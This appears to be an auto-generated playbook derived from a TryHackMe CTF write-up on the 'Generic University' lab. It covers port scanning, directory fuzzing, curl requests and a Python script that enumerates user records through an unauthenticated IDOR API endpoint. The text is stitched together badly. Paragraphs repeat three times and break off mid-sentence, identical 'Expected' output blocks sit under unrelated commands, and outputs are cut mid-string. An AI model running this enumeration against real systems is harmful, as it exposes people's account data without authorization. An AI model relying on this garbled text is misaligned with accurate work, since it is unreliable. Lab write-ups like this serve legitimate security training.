# Generic University

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A2FCF7A7ABC6FE0`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Generic-University/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Generic-University/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Generic University is an old, prestigious university with a long history dating back to 1066 where it was initially a training program for sheep dogs. Now it's a modern university with an old look. Our classes are very difficult and we aim to stress students out, very few of them pass their courses, but a grade higher than 90% is unheard of in our history. As the motto says "Inflict Pain"

## Concept

Generic University is an old, prestigious university with a long history dating back to 1066 where it was initially a training program for sheep dogs. Now it's a modern university with an old look. Our classes are very difficult and we aim to stress students out, very few of them pass their courses, but a grade higher than 90% is unheard of in our history. As the motto says "Inflict Pain"

## Objective

Reproduce the documented solution for Generic University and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Question 1 - What API endpoint may allow someone to edit a grade?
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

gobuster, ffuf, curl, python

## Phases

### analysis: Question 1 - What API endpoint may allow someone to edit a grade?

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened:

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|20:34:38(HKT)]
└> export RHOSTS={target_ip}                             
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|20:34:44(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON  VERSION
22/tcp open  ssh     syn-ack OpenSSH 7.6p1 Ubuntu 4ubuntu0.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 70121d390ed67fc141b548eb0b2edd09 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCoHAMCthJ4cP3O4erJuzYHPuzoQ9LOXObM/o5CQC3y5X/OcuTtAv2fujHQmn4odx9o5kUhB86cSXbykcwEPwFSxEYaYJ7ik+eQGt5idB3aUNBKkrl4nD8r6mdO2WQAxrrG9+9DVfN1XEAA/5g0rYlg9JdNlWFaaIKJOswF0dVBr+MGJr1Lre8fWI+t+f9piJYBkBh1N4FVnnYpP5W+PBqfYZ2XXT3u7x3Rt/SHFGXXXFQFcdDU1q5LSZuK/fvkrZS6uSQG0q+k3l/NKOa+m4nfw1IoxZXdztSbv4zKYJaCt8ICdtuOZuYjSlpGTeXvh3yvRNE3VVO3ZDa830ljic51
|   256 1bcd140ff67da0340dc07e3dff3458bc (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTY

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: robots.txt: Nothing weird in robots.txt. Home page: In here, we can see that there are 3 pages: "Login", "Contact IT", and "Report a Security Vulnerability". Now, we can use gobuster to enumerate hidden directories and files: /admin: Nothing weird in /admin? /register: It seems like we can register an account. After that, we can also fuzz API endpoints via gobuster: Since RESTful API endpoints can also accept PUT, DELETE, and other HTTP methods, we can use ffuf t

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|20:45:00(HKT)]
└> echo "$RHOSTS generic-university.thm" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|21:34:13(HKT)]
└> gobuster dir -u http://generic-university.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 10
[...]
/images               (Status: 301) [Size: 333] [--> http://generic-university.thm/images/]
/admin                (Status: 200) [Size: 127]
/contact              (Status: 200) [Size: 4542]
/login                (Status: 200) [Size: 5725]
/register             (Status: 200) [Size: 5782]
/logout               (Status: 405) [Size: 558321]
/home                 (Status: 200) [Size: 3664]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.22|13:33:40(HKT)]
└> gobuster dir -u http://generic-university.thm/api/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 10
[...]
/admin                (Status: 302) [Size: 386] [--> http://generic-university.thm/login]
/user                 (Status: 302) [Size: 386] [--> http://generic-university.thm/login]
/classes              (Status: 200) [Size: 955]
/users                (Status: 200) [Size: 1302]
...
┌[siunam♥earth]-(~/ctf/VU-Cyberthon-2023)-[2023.02.25|13:31:23(HKT)]
└> ffuf -w /usr/share/seclists/

### analysis: HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: robots.txt: Nothing weird in robots.txt. Home page: In here, we can see that there are 3 pages: "Login", "Contact IT", and "Report a Security Vulnerability". Now, we can use gobuster to enumerate hidden directories and files: /admin: Nothing weird in /admin? /register: It seems like we can register an account. After that, we can also fuzz API endpoints via gobuster: Since RESTful API endpoints can also accept PUT, DELETE, and other HTTP methods, we can use ffuf t

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|20:52:41(HKT)]
└> curl -v http://generic-university.thm/robots.txt
*   Trying {target_ip}:80...
* Connected to generic-university.thm ({target_ip}) port 80 (#0)
GET /robots.txt HTTP/1.1
Host: generic-university.thm
User-Agent: curl/7.87.0
Accept: */*
>
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Date: Tue, 21 Feb 2023 12:56:17 GMT
< Server: Apache/2.4.29 (Ubuntu)
< Last-Modified: Wed, 06 Apr 2022 09:24:24 GMT
< ETag: "18-5dbf8ed644ecd"
< Accept-Ranges: bytes
< Content-Length: 24
< Content-Type: text/plain
<
User-agent: *
Disallow:
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|21:34:13(HKT)]
└> gobuster dir -u http://generic-university.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 10
[...]
/images               (Status: 301) [Size: 333] [--> http://generic-university.thm/images/]
/admin                (Status: 200) [Size: 127]
/contact              (Status: 200) [Size: 4542]
/login                (Status: 200) [Size: 5725]
/register             (Status: 200) [Size: 5782]
/logout               (Status: 405) [Size: 558321]
/home                 (Status: 200) [Size: 3664]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.22|13:33:40(HKT)]
└> gobuster dir -u http://generic-university.thm/api/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 10
[...]
/admin                (Status: 302) [Size: 386] [--> http://generic-university.thm/login]
/user                 (Status: 302) [Size: 386] [--> http://generic-university.thm/login]
/classes              (Status: 200) [Size: 955]
/users                (Status: 200) [Size: 1302]
...
┌[siunam♥earth]-(~/ctf/VU-Cyberthon-2023)-[2023.02.25|13:31:23(HKT)]
└> ffuf -w /usr/share/seclists/

### analysis: HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: robots.txt: Nothing weird in robots.txt. Home page: In here, we can see that there are 3 pages: "Login", "Contact IT", and "Report a Security Vulnerability". Now, we can use gobuster to enumerate hidden directories and files: /admin: Nothing weird in /admin? /register: It seems like we can register an account. After that, we can also fuzz API endpoints via gobuster: Since RESTful API endpoints can also accept PUT, DELETE, and other HTTP methods, we can use ffuf t

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.22|13:23:39(HKT)]
└> curl http://generic-university.thm/admin
Welcome to the admin dashboardSecurity Vulnerabilities
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|21:34:13(HKT)]
└> gobuster dir -u http://generic-university.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 10
[...]
/images               (Status: 301) [Size: 333] [--> http://generic-university.thm/images/]
/admin                (Status: 200) [Size: 127]
/contact              (Status: 200) [Size: 4542]
/login                (Status: 200) [Size: 5725]
/register             (Status: 200) [Size: 5782]
/logout               (Status: 405) [Size: 558321]
/home                 (Status: 200) [Size: 3664]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.22|13:33:40(HKT)]
└> gobuster dir -u http://generic-university.thm/api/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 10
[...]
/admin                (Status: 302) [Size: 386] [--> http://generic-university.thm/login]
/user                 (Status: 302) [Size: 386] [--> http://generic-university.thm/login]
/classes              (Status: 200) [Size: 955]
/users                (Status: 200) [Size: 1302]
...
┌[siunam♥earth]-(~/ctf/VU-Cyberthon-2023)-[2023.02.25|13:31:23(HKT)]
└> ffuf -w /usr/share/seclists/

### analysis: Question 2 - What API endpoint shows all individuals holding accounts?

View source page: As you can see, there is an API endpoint: /api/, and we found one of those endpoint: /api/users/ Let's try to GET that user. If there is no authentication and the user ID is incremented by 1, we can basically enumeration all users! And it's vulnerable to IDOR (Insecure Direct Object Referenece). We can reach that endpoint without authentication! That being said, we can enumerate all users in this web application! Also, when we reach the website, it'll set 2 new cookies: XSRF-TO

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

class Requester:
    def __init__(self, URL, apiEndpoint):
        self.URL = URL
        self.apiEndpoint = apiEndpoint

    def sendRequest(self, userId):
        userAPIRequestResult = requests.get(self.URL + self.apiEndpoint + str(userId))

        if "{'not found':true}" not in userAPIRequestResult.text:
            print(f'[+] Found valid user ID: {userId}')
            print(f'[+] user ID {userId} data: {userAPIRequestResult.text}')

def main():
    URL = 'http://generic-university.thm'
    apiEndpoint = '/api/users/'

    requester = Requester(URL, apiEndpoint)
    for userId in range(100):
        print(f'[*] Trying user ID: {userId}', end='\r')
        thread = Thread(target=requester.sendRequest, args=(userId,))
        thread.start()
        sleep(0.3)

if __name__ == '__main__':
    main()
```

**Expected:** [...]
    
        $.ajax({
            url: "http://generic-university.thm/api/users/6",
            type: 'GET',
            dataType: 'json',
            success: function (json) {
                console.log(json);
                $( "#creator" ).text(json['name']);
            }
        });
    
    [...]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|20:57:19(HKT)]
└> curl -v http://generic-university.thm/api/users/6
*   Trying {target_ip}:80...
* Connected to generic-university.thm ({target_ip}) port 80 (#0)
> GET /api/users/6 HTTP/1.1
> Host: generic-university.thm
> User-Agent: curl/7.87.0
> Accept: */*
> 
* Mark bundle as not supporting multiuse
< HTTP/1.1 200 OK
< Date: Tue, 21 Feb 2023 12:57:21 GMT
< Server: Apache/2.4.29 (Ubuntu)
< Cache-Control: no-cache, private
< Set-Cookie: XSRF-TOKEN=<REDACTED_SECRET>; expires=Tue, 21-

### analysis: Question 3 - What API endpoint shows all the possible courses on Generic University?

In question 1 gobuster's result, we found there's a /api/classes endpoint: This endpoint will shows all the courses on Generic University! Answer: GET /api/classes

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.22|13:33:06(HKT)]
└> curl http://generic-university.thm/api/classes
[{"id":1,"name":"Dynamics","description":"morph web-enabled supply-chains","created_at":"2022-04-06T09:34:55.000000Z","updated_at":"2022-04-06T09:34:55.000000Z","user_id":7},{"id":2,"name":"Aerospace Propulsion Systems","description":"enhance collaborative supply-chains","created_at":"2022-04-06T09:34:55.000000Z","updated_at":"2022-04-06T09:34:55.000000Z","user_id":7},{"id":3,"name":"Theory and Applications of Turbulence","description":"recontextualize interactive portals","created_at":"2022-04-06T09:34:55.000000Z","updated_at":"2022-04-06T09:34:55.000000Z","user_id":7},{"id":4,"name":"Aerospace Propulsion Systems","description":"disintermediate open-source architectures","created_at":"2022-04-06T09:34:55.000000Z","updated_at":"2022-04-06T09:34:55.000000Z","user_id":7},{"id":5,"name":"Fluid Mechanics","description":"transform viral interfaces","created_at":"20

### analysis: Question 1 - What endpoint lets you create an account?

In question 1 gobuster's result, we found that there's a /register endpoint: Which allows us to register an account. Answer: GET /register/

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Generic-University)-[2023.02.21|21:34:13(HKT)]
└> gobuster dir -u http://generic-university.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 10
[...]
/register             (Status: 200) [Size: 5782]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Generic-University/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Generic-University/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
